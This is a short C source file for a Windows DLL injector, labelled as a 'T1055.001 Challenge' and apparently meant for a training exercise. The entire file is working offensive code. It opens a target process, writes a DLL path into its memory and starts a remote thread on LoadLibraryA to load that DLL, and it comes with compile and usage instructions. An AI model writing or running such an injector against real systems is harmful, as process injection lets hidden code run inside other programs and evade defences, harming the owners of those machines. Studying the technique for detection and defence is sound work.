/*
 * T1055.001 Challenge – DLL Injector
 * Injects payload.dll into a target process by PID.
 * Compile (MinGW): x86_64-w64-mingw32-gcc injector.c -o injector.exe -lkernel32
 * Usage: injector.exe <PID> <full_path_to_payload.dll>
 */
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>

int main(int argc, char *argv[]) {
    if (argc != 3) {
        printf("Usage: %s <PID> <DLL_PATH>\n", argv[0]);
        return 1;
    }
    DWORD pid     = (DWORD)atoi(argv[1]);
    char *dllPath = argv[2];
    SIZE_T dllLen = strlen(dllPath) + 1;

    HANDLE hProc = OpenProcess(
        PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD,
        FALSE, pid);
    if (!hProc) {
        printf("[-] OpenProcess failed: %lu\n", GetLastError());
        return 1;
    }
    LPVOID remote = VirtualAllocEx(hProc, NULL, dllLen, MEM_COMMIT, PAGE_READWRITE);
    if (!remote) { CloseHandle(hProc); return 1; }

    WriteProcessMemory(hProc, remote, dllPath, dllLen, NULL);

    HANDLE hThread = CreateRemoteThread(hProc, NULL, 0,
        (LPTHREAD_START_ROUTINE)GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA"),
        remote, 0, NULL);
    if (!hThread) {
        printf("[-] CreateRemoteThread failed: %lu\n", GetLastError());
        VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 1;
    }
    WaitForSingleObject(hThread, 5000);
    printf("[+] DLL injected into PID %lu\n", pid);
    VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
    CloseHandle(hThread);
    CloseHandle(hProc);
    return 0;
}
